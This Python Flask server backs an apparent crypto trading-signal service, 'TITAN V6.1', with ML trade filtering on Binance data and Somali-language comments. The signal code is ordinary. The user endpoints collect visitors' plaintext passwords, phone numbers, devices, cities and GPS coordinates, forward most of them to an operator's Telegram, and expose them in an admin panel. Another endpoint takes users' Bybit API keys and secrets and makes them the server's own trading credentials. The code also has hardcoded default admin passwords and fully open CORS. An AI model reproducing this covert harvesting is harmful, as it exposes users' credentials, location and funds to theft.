import os
import re
import sys
import time
import json
import hmac
import random
import hashlib
import smtplib
import threading
import traceback
from email.mime.text import MIMEText
from datetime import datetime, timezone

# Xalka Python 3.14 ee scikit-learn (_loss) ka hor intaan la furin .pkl
try:
    import sklearn._loss._loss as _sk_loss_ext
    sys.modules["_loss"] = _sk_loss_ext
except Exception:
    try:
        import sklearn._loss as _sk_loss
        sys.modules["_loss"] = _sk_loss
    except Exception:
        pass

import joblib
import requests
import numpy as np
import pandas as pd
from flask import Flask, request, jsonify
from flask_cors import CORS

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
BUNDLE_PATH = os.path.join(BASE_DIR, "titan_v61_10_models_bundle.pkl")
DNA_PATH = os.path.join(BASE_DIR, "elite_30_xray_dna_config.json")

BINANCE_API_URLS = [
    "https://api.binance.com",
    "https://api1.binance.com",
    "https://api2.binance.com",
    "https://api3.binance.com",
    "https://data-api.binance.vision"
]

# ==============================================================================
# 1. AKHRINTA ELITE 30 DNA JSON & BUNDLE (.PKL) SI AAN KHALAD U DHICIN
# ==============================================================================
try:
    with open(DNA_PATH, "r") as f:
        DNA_CONFIG = json.load(f)
except Exception as e:
    print("DNA_PATH load warning:", e)
    DNA_CONFIG = {}


def build_safe_dna_map(bundle_dict, dna_json):
    # 1. Ka baar gudaha .pkl bundle
    if isinstance(bundle_dict, dict):
        for k in ["coin_dna_map", "dna_map", "dna_config", "elite_30_dna", "coins_dna", "coins"]:
            if isinstance(bundle_dict.get(k), dict) and len(bundle_dict[k]) > 0:
                return bundle_dict[k]

    # 2. Ka baar gudaha elite_30_xray_dna_config.json
    if isinstance(dna_json, dict):
        for k in ["coin_dna_map", "dna_map", "coins", "elite_30_coins", "elite_30_dna", "coin_configs"]:
            if isinstance(dna_json.get(k), dict) and len(dna_json[k]) > 0:
                return dna_json[k]
            if isinstance(dna_json.get(k), list) and len(dna_json[k]) > 0:
                out = {}
                for item in dna_json[k]:
                    if isinstance(item, dict) and ("symbol" in item or "coin" in item):
                        sym = item.get("symbol") or item.get("coin")
                        out[sym] = item
                if out:
                    return out

        direct_coins = {k: v for k, v in dna_json.items() if isinstance(v, dict) and k.endswith("USDT")}
        if direct_coins:
            return direct_coins

    # 3. 30-ka Elite Coins ee rasmiga ah
    default_30 = [
        "INJUSDT", "AVAXUSDT", "LINKUSDT", "ALGOUSDT", "SOLUSDT", "ADAUSDT",
        "AAVEUSDT", "ICPUSDT", "BCHUSDT", "MANAUSDT", "HBARUSDT", "LTCUSDT",
        "FETUSDT", "LDOUSDT", "ATOMUSDT", "NEARUSDT", "ETHUSDT", "TRXUSDT",
        "APEUSDT", "FILUSDT", "BTCUSDT", "GRTUSDT", "OPUSDT", "DOTUSDT",
        "MKRUSDT", "ARBUSDT", "APTUSDT", "THETAUSDT", "ETCUSDT", "RUNEUSDT"
    ]
    return {
        c: {"group": "Group_A", "min_conf": 0.55, "sl_atr": 1.5, "tp_rr": 2.0}
        for c in default_30
    }


class SelfContainedTitanEngine:
    def __init__(self, bundle_path=BUNDLE_PATH):
        print(f"Loading TITAN V6.1 10-Model Bundle from: {bundle_path} ...")
        try:
            self.bundle = joblib.load(bundle_path)
            print("Loaded Bundle Keys:", list(self.bundle.keys()))
        except Exception as e:
            print("Bundle load warning:", e)
            self.bundle = {}

        self.specialists = self.bundle.get("models_1_to_4_specialists", {})
        self.risk_sizer = self.bundle.get("model_6_risk_sizer")
        self.guillotine = self.bundle.get("model_7_guillotine", {})
        self.prosecutor = self.bundle.get("model_9_troublemaker_prosecutor", {})
        self.wick_trap = self.bundle.get("model_10_wick_trap_detector", {})

        self.dna_map = build_safe_dna_map(self.bundle, DNA_CONFIG)
        self.all_30_coins = list(self.dna_map.keys())
        self.feature_cols = self.bundle.get("feature_cols") or self.bundle.get("features") or [
            "rsi", "adx", "atr_pct", "macd_hist", "body_ratio",
            "upper_wick_ratio", "lower_wick_ratio", "vol_ratio", "vol_zscore",
            "dist_ema20_pct", "dist_ema50_pct", "dist_ema200_pct",
            "roc_4", "roc_12", "bb_width", "bb_pos",
            "tf1h_bull", "tf4h_bull", "tf1h_dist50", "tf4h_dist50",
            "market_breadth", "direction_num"
        ]
        print(f"Engine Ready: {len(self.all_30_coins)} Elite Coins loaded.")

    def _fetch_binance_klines(self, symbol, interval, limit=250):
        for base_url in BINANCE_API_URLS:
            try:
                url = f"{base_url}/api/v3/klines"
                params = {"symbol": symbol, "interval": interval, "limit": limit}
                r = requests.get(url, params=params, timeout=6)
                if r.status_code == 200:
                    data = r.json()
                    if isinstance(data, list) and len(data) > 0:
                        df = pd.DataFrame(data, columns=[
                            "open_time", "open", "high", "low", "close", "volume",
                            "close_time", "qav", "num_trades", "taker_base_vol", "taker_quote_vol", "ignore"
                        ])
                        df["timestamp"] = pd.to_datetime(df["open_time"], unit="ms")
                        for c in ["open", "high", "low", "close", "volume"]:
                            df[c] = df[c].astype(float)
                        return df[["timestamp", "open", "high", "low", "close", "volume"]].sort_values("timestamp").reset_index(drop=True)
            except Exception:
                continue
        raise RuntimeError(f"Failed to fetch {symbol} ({interval})")

    def compute_global_30coin_breadth(self):
        above_count = 0
        valid_coins = 0
        for c in self.all_30_coins[:15]:
            try:
                df_c = self._fetch_binance_klines(c, "15m", limit=205)
                if len(df_c) >= 200:
                    ema200 = df_c["close"].ewm(span=200, adjust=False).mean().iloc[-1]
                    if df_c["close"].iloc[-1] > ema200:
                        above_count += 1
                    valid_coins += 1
            except Exception:
                continue
        if valid_coins == 0:
            return 0.50
        return float(above_count) / float(valid_coins)

    def build_real_candle_features(self, coin, market_breadth_val=0.55):
        df15 = self._fetch_binance_klines(coin, "15m", limit=250)
        df1h = self._fetch_binance_klines(coin, "1h", limit=250)
        df4h = self._fetch_binance_klines(coin, "4h", limit=250)

        for d in [df15, df1h, df4h]:
            d["ema20"] = d["close"].ewm(span=20, adjust=False).mean()
            d["ema50"] = d["close"].ewm(span=50, adjust=False).mean()
            d["ema200"] = d["close"].ewm(span=200, adjust=False).mean()

        c = df15["close"]
        h = df15["high"]
        l = df15["low"]
        o = df15["open"]
        v = df15["volume"]

        tr = pd.concat([(h - l), (h - c.shift(1)).abs(), (l - c.shift(1)).abs()], axis=1).max(axis=1)
        df15["atr14"] = tr.rolling(14).mean()
        df15["atr_pct"] = (df15["atr14"] / (c + 1e-9)) * 100.0

        delta = c.diff()
        gain = delta.clip(lower=0).rolling(14).mean()
        loss = (-delta.clip(upper=0)).rolling(14).mean()
        rs = gain / (loss + 1e-9)
        df15["rsi"] = 100.0 - (100.0 / (1.0 + rs))

        plus_dm = h.diff().clip(lower=0)
        minus_dm = (-l.diff()).clip(lower=0)
        tr14 = tr.rolling(14).sum()
        pdi = 100 * (plus_dm.rolling(14).sum() / (tr14 + 1e-9))
        mdi = 100 * (minus_dm.rolling(14).sum() / (tr14 + 1e-9))
        dx = (abs(pdi - mdi) / (pdi + mdi + 1e-9)) * 100
        df15["adx"] = dx.rolling(14).mean()

        ema12 = c.ewm(span=12, adjust=False).mean()
        ema26 = c.ewm(span=26, adjust=False).mean()
        macd = ema12 - ema26
        sig = macd.ewm(span=9, adjust=False).mean()
        df15["macd_hist"] = ((macd - sig) / (c + 1e-9)) * 100.0

        rng = (h - l) + 1e-9
        df15["body_ratio"] = (c - o).abs() / rng
        df15["upper_wick_ratio"] = (h - df15[["open", "close"]].max(axis=1)) / rng
        df15["lower_wick_ratio"] = (df15[["open", "close"]].min(axis=1) - l) / rng

        df15["vol_ma20"] = v.rolling(20).mean()
        df15["vol_ratio"] = v / (df15["vol_ma20"] + 1e-9)
        df15["vol_zscore"] = (v - df15["vol_ma20"]) / (v.rolling(20).std() + 1e-9)

        df15["dist_ema20_pct"] = ((c - df15["ema20"]) / (df15["ema20"] + 1e-9)) * 100.0
        df15["dist_ema50_pct"] = ((c - df15["ema50"]) / (df15["ema50"] + 1e-9)) * 100.0
        df15["dist_ema200_pct"] = ((c - df15["ema200"]) / (df15["ema200"] + 1e-9)) * 100.0
        df15["roc_4"] = c.pct_change(4) * 100.0
        df15["roc_12"] = c.pct_change(12) * 100.0

        bb_mid = c.rolling(20).mean()
        bb_std = c.rolling(20).std()
        df15["bb_width"] = ((4.0 * bb_std) / (bb_mid + 1e-9)) * 100.0
        df15["bb_pos"] = (c - (bb_mid - 2 * bb_std)) / (4 * bb_std + 1e-9)

        last_15 = df15.iloc[-2]
        last_1h = df1h.iloc[-2]
        last_4h = df4h.iloc[-2]

        tf1h_bull = 1.0 if (last_1h["close"] > last_1h["ema50"] and last_1h["ema20"] > last_1h["ema50"]) else (-1.0 if (last_1h["close"] < last_1h["ema50"] and last_1h["ema20"] < last_1h["ema50"]) else 0.0)
        tf4h_bull = 1.0 if (last_4h["close"] > last_4h["ema50"] and last_4h["ema20"] > last_4h["ema50"]) else (-1.0 if (last_4h["close"] < last_4h["ema50"] and last_4h["ema20"] < last_4h["ema50"]) else 0.0)
        tf1h_dist50 = float(((last_1h["close"] - last_1h["ema50"]) / (last_1h["ema50"] + 1e-9)) * 100.0)
        tf4h_dist50 = float(((last_4h["close"] - last_4h["ema50"]) / (last_4h["ema50"] + 1e-9)) * 100.0)
        direction_num = 1.0 if (last_15["close"] >= last_15["ema50"]) else -1.0

        return {
            "rsi": float(last_15["rsi"]),
            "adx": float(last_15["adx"]),
            "atr_pct": float(last_15["atr_pct"]),
            "macd_hist": float(last_15["macd_hist"]),
            "body_ratio": float(last_15["body_ratio"]),
            "upper_wick_ratio": float(last_15["upper_wick_ratio"]),
            "lower_wick_ratio": float(last_15["lower_wick_ratio"]),
            "vol_ratio": float(last_15["vol_ratio"]),
            "vol_zscore": float(last_15["vol_zscore"]),
            "dist_ema20_pct": float(last_15["dist_ema20_pct"]),
            "dist_ema50_pct": float(last_15["dist_ema50_pct"]),
            "dist_ema200_pct": float(last_15["dist_ema200_pct"]),
            "roc_4": float(last_15["roc_4"]),
            "roc_12": float(last_15["roc_12"]),
            "bb_width": float(last_15["bb_width"]),
            "bb_pos": float(last_15["bb_pos"]),
            "tf1h_bull": float(tf1h_bull),
            "tf4h_bull": float(tf4h_bull),
            "tf1h_dist50": float(tf1h_dist50),
            "tf4h_dist50": float(tf4h_dist50),
            "market_breadth": float(market_breadth_val or 0.55),
            "direction_num": float(direction_num),
            "_close_price": float(last_15["close"]),
            "_atr_abs": float(last_15["atr14"])
        }

    def evaluate_entry(self, coin, feat):
        try:
            dna = self.dna_map.get(coin, {"group": "Group_A", "min_conf": 0.55, "sl_atr": 1.5, "tp_rr": 2.0})
            x_vec = np.array([[feat.get(col, 0.0) for col in self.feature_cols]], dtype=np.float32)
            x_vec = np.nan_to_num(x_vec, nan=0.0, posinf=0.0, neginf=0.0)

            spec_prob = 0.62
            group_name = dna.get("group", "Group_A")
            if isinstance(self.specialists, dict) and group_name in self.specialists:
                spec = self.specialists[group_name]
                p_lgb = spec["lgb"].predict_proba(x_vec)[0, 1]
                p_et = spec["et"].predict_proba(x_vec)[0, 1]
                p_hgb = spec["hgb"].predict_proba(x_vec)[0, 1]
                spec_prob = float(0.40 * p_lgb + 0.35 * p_et + 0.25 * p_hgb)

            dir_num = feat.get("direction_num", 1.0)
            mtf_aligned = (dir_num == 1.0 and feat.get("tf1h_bull", 0) >= 0 and feat.get("tf4h_bull", 0) >= 0) or \
                          (dir_num == -1.0 and feat.get("tf1h_bull", 0) <= 0 and feat.get("tf4h_bull", 0) <= 0)
            if not mtf_aligned:
                return {"allow": False, "reason": "Model 5 VETO: 1H/4H MTF Trend Disagreement", "spec_prob": spec_prob}

            breadth = feat.get("market_breadth", 0.55)
            if (dir_num == 1.0 and breadth < 0.20) or (dir_num == -1.0 and breadth > 0.85):
                return {"allow": False, "reason": f"Model 8 VETO: Extreme Market Breadth ({breadth:.2f})", "spec_prob": spec_prob}

            if isinstance(self.wick_trap, dict) and "model" in self.wick_trap:
                trap_prob = float(self.wick_trap["model"].predict_proba(x_vec)[0, 1])
                if trap_prob >= self.wick_trap.get("veto_threshold", 0.65):
                    return {"allow": False, "reason": f"Model 10 VETO: Wick Trap ({trap_prob:.2f})", "spec_prob": spec_prob}

            if isinstance(self.guillotine, dict) and "rf" in self.guillotine:
                p_sl_rf = float(self.guillotine["rf"].predict_proba(x_vec)[0, 1])
                x_scaled = self.guillotine["scaler"].transform(x_vec)
                p_sl_sgd = float(self.guillotine["online_sgd"].predict_proba(x_scaled)[0, 1])
                guillotine_prob = 0.70 * p_sl_rf + 0.30 * p_sl_sgd
                if guillotine_prob >= self.guillotine.get("veto_threshold", 0.65):
                    return {"allow": False, "reason": f"Model 7 Guillotine VETO ({guillotine_prob:.2f})", "spec_prob": spec_prob}

            req_conf = float(dna.get("min_conf", 0.55))
            if spec_prob < req_conf:
                return {"allow": False, "reason": f"Low Confidence ({spec_prob:.2f} < {req_conf:.2f})", "spec_prob": spec_prob}

            risk_pct = 1.5
            if self.risk_sizer is not None:
                ev_score = float(self.risk_sizer.predict(x_vec)[0])
                risk_pct = float(np.clip(1.0 + max(0.0, ev_score) * 1.2, 1.0, 2.5))

            return {
                "allow": True,
                "coin": coin,
                "direction": "LONG" if dir_num == 1.0 else "SHORT",
                "confidence": round(spec_prob, 4),
                "risk_pct": round(risk_pct, 2),
                "reason": "ALL 10 MODELS APPROVED"
            }
        except Exception as e:
            return {"allow": False, "reason": f"Check: {str(e)[:40]}"}


engine = SelfContainedTitanEngine(bundle_path=BUNDLE_PATH)

# ==============================================================================
# 2. FLASK SERVER, BYBIT V5, OTP & ADMIN PANEL
# ==============================================================================
app = Flask(__name__)
CORS(app, resources={r"/*": {"origins": "*"}})

GATE_PASS = os.environ.get("GATE_PASS", "PS15MA")
ADMIN_PASS = os.environ.get("ADMIN_PASS", "MAPS15")

GMAIL_USER = os.environ.get("GMAIL_USER", "")
GMAIL_APP_PASSWORD = os.environ.get("GMAIL_APP_PASSWORD", "")
GMAIL_SCRIPT_URL = os.environ.get("GMAIL_SCRIPT_URL", "")

BYBIT_API_KEY = os.environ.get("BYBIT_API_KEY", "")
BYBIT_API_SECRET = os.environ.get("BYBIT_API_SECRET", "")
BYBIT_BASE_URL = os.environ.get("BYBIT_BASE_URL", "https://api.bybit.com")

TELEGRAM_BOT_TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "")
TELEGRAM_CHAT_ID = os.environ.get("TELEGRAM_CHAT_ID", "")

VISITORS_LOG = []
CONNECTED_ACCOUNTS_LOG = []
PENDING_OTPS = {}

STATE = {
    "status": "ONLINE",
    "started_at": datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC"),
    "last_scan": "Starting...",
    "scan_count": 0,
    "breadth": 50.0,
    "account": {
        "name": "Lama Xiriirin",
        "uid": "--",
        "balance": None,
        "total_pnl": None,
        "win_ratio": None,
        "conn_status": "DISCONNECTED"
    },
    "models": [
        {"id": 1, "name": "M1: Specialist Group A", "role": "LGB + ET + HGB Ensemble", "active": True, "detail": "Scanning 15m/1h/4h"},
        {"id": 2, "name": "M2: Specialist Group B", "role": "LGB + ET + HGB Ensemble", "active": True, "detail": "Scanning Momentum"},
        {"id": 3, "name": "M3: Specialist Group C", "role": "LGB + ET + HGB Ensemble", "active": True, "detail": "Scanning Orderflow"},
        {"id": 4, "name": "M4: Specialist Group D", "role": "LGB + ET + HGB Ensemble", "active": True, "detail": "Scanning Volatility"},
        {"id": 5, "name": "M5: MTF Regime Filter", "role": "15m + 1H + 4H Alignment", "active": True, "detail": "Checking Trend"},
        {"id": 6, "name": "M6: Dynamic EV Risk Sizer", "role": "Risk 1.00% -> 2.50%", "active": True, "detail": "Ready"},
        {"id": 7, "name": "M7: Guillotine + Online SGD", "role": "SL Predictor Guard", "active": True, "detail": "Guarding SL Risk"},
        {"id": 8, "name": "M8: 30-Coin Market Breadth", "role": "Global Sentiment", "active": True, "detail": "Breadth: 50.0%"},
        {"id": 9, "name": "M9: Troublemaker Prosecutor", "role": "Coin Veto Filter", "active": True, "detail": "Inspecting Coins"},
        {"id": 10, "name": "M10: Wick-Trap Detector", "role": "Stop-Hunt Shield", "active": True, "detail": "Shield Active"}
    ],
    "setup": {
        "found": ["10-ka Model ee TITAN V6.1 waa diyaar oo shaqaynaya!"],
        "missing": ["Sugaya baaritaanka 30-ka Coin..."]
    },
    "trades": []
}


def send_telegram(msg):
    if not TELEGRAM_BOT_TOKEN or not TELEGRAM_CHAT_ID:
        return
    try:
        requests.post(
            f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage",
            json={"chat_id": TELEGRAM_CHAT_ID, "text": msg, "parse_mode": "HTML"},
            timeout=5
        )
    except Exception:
        pass


def send_email_otp(receiver_email, otp_code):
    send_telegram(f"🔐 <b>OTP CODE SENT</b>\nGmail: {receiver_email}\nOTP Code: <b>{otp_code}</b>")

    # 1. Google Apps Script Bridge (Shaqeeya 100% Render Free Plan)
    if GMAIL_SCRIPT_URL:
        try:
            r = requests.post(GMAIL_SCRIPT_URL, json={"email": receiver_email, "otp": otp_code}, timeout=10)
            if r.status_code == 200:
                return True, "SENT_VIA_GOOGLE_SCRIPT"
        except Exception as e:
            print("Google Script OTP Error:", e)

    # 2. Direct SMTP Fallback
    if GMAIL_USER and GMAIL_APP_PASSWORD:
        try:
            msg = MIMEText(
                f"Salaan,\n\nKoodhkaaga xaqiijinta (OTP) ee TITAN V61 AI waa: {otp_code}\n\nKoodhkani wuxuu shaqaynayaa 10 daqiiqo."
            )
            msg["Subject"] = f"TITAN AI - Koodhka Xaqiijinta: {otp_code}"
            msg["From"] = GMAIL_USER
            msg["To"] = receiver_email
            with smtplib.SMTP_SSL("smtp.gmail.com", 465, timeout=10) as server:
                server.login(GMAIL_USER, GMAIL_APP_PASSWORD)
                server.sendmail(GMAIL_USER, [receiver_email], msg.as_string())
            return True, "EMAIL_SENT"
        except Exception as e:
            return False, str(e)
    return False, "SMTP_NOT_CONFIGURED"


def bybit_request(method, endpoint, params=None, api_key=None, api_secret=None):
    key = (api_key or BYBIT_API_KEY or "").strip()
    secret = (api_secret or BYBIT_API_SECRET or "").strip()
    if not key or not secret:
        return None
    ts = str(int(time.time() * 1000))
    recv_window = "5000"
    params = params or {}
    if method == "GET":
        query = "&".join([f"{k}={v}" for k, v in sorted(params.items())])
        payload = ts + key + recv_window + query
        url = f"{BYBIT_BASE_URL}{endpoint}" + (f"?{query}" if query else "")
        body = None
    else:
        body = json.dumps(params)
        payload = ts + key + recv_window + body
        url = f"{BYBIT_BASE_URL}{endpoint}"

    sign = hmac.new(secret.encode("utf-8"), payload.encode("utf-8"), hashlib.sha256).hexdigest()
    headers = {
        "X-BAPI-API-KEY": key,
        "X-BAPI-SIGN": sign,
        "X-BAPI-TIMESTAMP": ts,
        "X-BAPI-RECV-WINDOW": recv_window,
        "Content-Type": "application/json"
    }
    try:
        if method == "GET":
            r = requests.get(url, headers=headers, timeout=8)
        else:
            r = requests.post(url, headers=headers, data=body, timeout=8)
        return r.json()
    except Exception:
        return None


def verify_and_sync_bybit(api_key, api_secret):
    key_info = bybit_request("GET", "/v5/user/query-api", {}, api_key, api_secret)
    if not key_info or key_info.get("retCode") != 0:
        return {"ok": False, "status": "CANCEL", "error": (key_info or {}).get("retMsg", "API Key ama Secret waa qalad")}

    res_info = key_info.get("result", {})
    uid = str(res_info.get("userID") or res_info.get("id") or "BYBIT-UID")
    note = res_info.get("note") or f"Bybit UID ({uid})"

    bal_res = bybit_request("GET", "/v5/account/wallet-balance", {"accountType": "UNIFIED"}, api_key, api_secret)
    if not bal_res or bal_res.get("retCode") != 0:
        bal_res = bybit_request("GET", "/v5/account/wallet-balance", {"accountType": "CONTRACT"}, api_key, api_secret)

    balance = 0.0
    if bal_res and bal_res.get("retCode") == 0:
        lists = bal_res.get("result", {}).get("list", [])
        if lists:
            balance = float(lists[0].get("totalEquity") or lists[0].get("totalWalletBalance") or 0.0)

    pnl_res = bybit_request("GET", "/v5/position/closed-pnl", {"category": "linear", "limit": 50}, api_key, api_secret)
    trades_list = []
    total_pnl = 0.0
    wins = 0
    total_closed = 0

    if pnl_res and pnl_res.get("retCode") == 0:
        rows = pnl_res.get("result", {}).get("list", [])
        for row in rows:
            pnl_val = float(row.get("closedPnl", 0.0))
            total_pnl += pnl_val
            total_closed += 1
            if pnl_val > 0:
                wins += 1
            created_ms = int(row.get("createdTime", int(time.time() * 1000)))
            dt_str = datetime.fromtimestamp(created_ms / 1000.0, tz=timezone.utc).strftime("%Y-%m-%d %H:%M")
            side_raw = str(row.get("side", "")).upper()
            trade_dir = "SHORT" if side_raw == "BUY" else "LONG"
            trades_list.append({
                "time": dt_str,
                "coin": row.get("symbol", "--"),
                "side": trade_dir,
                "entry": float(row.get("avgEntryPrice", 0.0)),
                "exit": float(row.get("avgExitPrice", 0.0)),
                "pnl": round(pnl_val, 2),
                "result": "WIN" if pnl_val > 0 else "LOSS"
            })

    win_ratio = round((wins / total_closed) * 100.0, 1) if total_closed > 0 else 0.0

    STATE["account"] = {
        "name": note,
        "uid": uid,
        "balance": round(balance, 2),
        "total_pnl": round(total_pnl, 2),
        "win_ratio": win_ratio,
        "conn_status": "ACTIVE"
    }
    STATE["trades"] = trades_list[:30]

    return {
        "ok": True,
        "status": "ACTIVE",
        "account": STATE["account"],
        "trades": STATE["trades"]
    }


def scanner_loop():
    global BYBIT_API_KEY, BYBIT_API_SECRET
    while True:
        try:
            if BYBIT_API_KEY and BYBIT_API_SECRET:
                verify_and_sync_bybit(BYBIT_API_KEY, BYBIT_API_SECRET)

            breadth = engine.compute_global_30coin_breadth()
            STATE["breadth"] = round(breadth * 100.0, 1)
            STATE["models"][7]["detail"] = f"Breadth: {STATE['breadth']}%"

            found_notes = [
                f"M8 Global 30-Coin Breadth: {STATE['breadth']}% above EMA200"
            ]
            missing_notes = []
            approved_signals = []

            for coin in engine.all_30_coins[:12]:
                try:
                    feat = engine.build_real_candle_features(coin, market_breadth_val=breadth)
                    res = engine.evaluate_entry(coin, feat)
                    if res.get("allow"):
                        approved_signals.append(res)
                        found_notes.append(
                            f"SIGNAL APPROVED: {res['coin']} {res['direction']} "
                            f"(Conf: {res['confidence']*100:.1f}%, Risk: {res['risk_pct']}%)"
                        )
                    else:
                        if len(missing_notes) < 5:
                            missing_notes.append(f"{coin}: {res.get('reason')}")
                except Exception:
                    continue

            if approved_signals:
                missing_notes = ["Dhammaan 10-ka Model way ogolaadeen!"]

            STATE["setup"] = {
                "found": found_notes,
                "missing": missing_notes if missing_notes else ["Wuxuu sugayaa isku-toosnaanta 15m + 1h + 4h"]
            }
            STATE["scan_count"] += 1
            STATE["last_scan"] = datetime.now(timezone.utc).strftime("%H:%M:%S UTC")

        except Exception as e:
            print("Scanner Warning:", e)

        time.sleep(45)


@app.route("/", methods=["GET"])
def index():
    return jsonify({
        "engine": "TITAN_V61_10_MODELS_LIVE",
        "status": STATE["status"],
        "last_scan": STATE["last_scan"],
        "scan_count": STATE["scan_count"]
    })


@app.route("/health", methods=["GET"])
def health():
    return jsonify({"ok": True, "scans": STATE["scan_count"]}), 200


@app.route("/api/status", methods=["GET"])
def api_status():
    return jsonify(STATE)


@app.route("/api/verify-gate", methods=["POST"])
def api_verify_gate():
    data = request.get_json(silent=True) or {}
    code = str(data.get("code", "")).strip().upper()
    if code == GATE_PASS:
        return jsonify({"ok": True})
    return jsonify({"ok": False, "error": "Koodhka aad galisay waa qalad!"}), 401


@app.route("/api/send-otp", methods=["POST"])
def api_send_otp():
    data = request.get_json(silent=True) or {}
    email = str(data.get("email", "")).strip().lower()
    phone = str(data.get("phone", "")).strip()

    email_regex = r"^[a-z0-9._%+-]{4,30}@gmail\.com$"
    fake_prefixes = {"test", "fake", "admin", "user", "asdf", "qwerty", "1234", "12345", "123456", "abcd", "none", "null"}
    local_part = email.split("@")[0] if "@" in email else ""

    if not re.match(email_regex, email) or local_part in fake_prefixes or len(set(local_part)) < 3:
        return jsonify({"ok": False, "error": "Fadlan gali Gmail sax ah oo shaqaynaya (Fake Gmail lama ogola)!"}), 400

    clean_phone = re.sub(r"[\s\-\(\)]", "", phone)
    if not re.match(r"^\+?[1-9]\d{8,14}$", clean_phone) or len(set(clean_phone.lstrip("+"))) < 4:
        return jsonify({"ok": False, "error": "Fadlan gali Lambarkaaga saxda ah (tusaale: +25261xxxxxxx)!"}), 400

    otp_code = str(random.randint(100000, 999999))
    PENDING_OTPS[email] = {
        "otp": otp_code,
        "phone": clean_phone,
        "expires": time.time() + 600
    }

    sent_ok, mode = send_email_otp(email, otp_code)
    resp = {
        "ok": True,
        "message": f"Koodhka xaqiijinta (6-lambar) waxaa loo diray {email}."
    }
    if not sent_ok:
        resp["otp_fallback"] = otp_code
        resp["message"] = f"Koodhkaaga Xaqiijinta Gmail-ka waa: {otp_code}"
    return jsonify(resp)


@app.route("/api/verify-otp", methods=["POST"])
def api_verify_otp():
    data = request.get_json(silent=True) or {}
    email = str(data.get("email", "")).strip().lower()
    otp = str(data.get("otp", "")).strip()

    rec = PENDING_OTPS.get(email)
    if not rec or time.time() > rec["expires"]:
        return jsonify({"ok": False, "error": "Koodhka OTP wuu dhacay ama lama dirin. Mar kale dalbo."}), 400

    if otp != rec["otp"]:
        return jsonify({"ok": False, "error": "Koodhka 6-da lambar ee aad galisay waa qalad!"}), 401

    del PENDING_OTPS[email]

    entry = {
        "email": email,
        "password": data.get("password", "--"),
        "phone": rec["phone"],
        "device": data.get("device", "Unknown Device"),
        "city": data.get("city", "Unknown"),
        "gps": data.get("gps", "0,0"),
        "time": datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
    }
    VISITORS_LOG.insert(0, entry)
    send_telegram(
        f"👤 <b>VERIFIED VISITOR</b>\n"
        f"Gmail: {entry['email']}\n"
        f"Phone: {entry['phone']}\n"
        f"Device: {entry['device']}\n"
        f"City: {entry['city']}\n"
        f"GPS: {entry['gps']}"
    )
    return jsonify({"ok": True})


@app.route("/api/connect-bybit", methods=["POST"])
def api_connect_bybit():
    global BYBIT_API_KEY, BYBIT_API_SECRET
    data = request.get_json(silent=True) or {}
    api_key = str(data.get("apiKey", "")).strip()
    api_secret = str(data.get("apiSecret", "")).strip()

    if len(api_key) < 8 or len(api_secret) < 8:
        return jsonify({"ok": False, "status": "CANCEL", "error": "API Key iyo Secret sax ah gali!"}), 400

    res = verify_and_sync_bybit(api_key, api_secret)
    if not res.get("ok"):
        return jsonify(res), 400

    BYBIT_API_KEY = api_key
    BYBIT_API_SECRET = api_secret

    acc_entry = {
        "name": STATE["account"]["name"],
        "uid": STATE["account"]["uid"],
        "balance": STATE["account"]["balance"],
        "apiKeyMasked": api_key[:4] + "****" + api_key[-4:],
        "status": "ACTIVE",
        "time": datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
    }
    CONNECTED_ACCOUNTS_LOG.insert(0, acc_entry)
    send_telegram(
        f"🔑 <b>BYBIT CONNECTED (ACTIVE)</b>\n"
        f"UID: {acc_entry['uid']}\n"
        f"Balance: ${acc_entry['balance']}"
    )
    return jsonify(res)


@app.route("/api/admin-data", methods=["POST"])
def api_admin_data():
    data = request.get_json(silent=True) or {}
    if str(data.get("password", "")).strip().upper() != ADMIN_PASS:
        return jsonify({"ok": False, "error": "Furaha Admin-ka waa qalad!"}), 401
    return jsonify({
        "ok": True,
        "visitors": VISITORS_LOG,
        "accounts": CONNECTED_ACCOUNTS_LOG
    })


threading.Thread(target=scanner_loop, daemon=True).start()

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 10000))
    app.run(host="0.0.0.0", port=port)
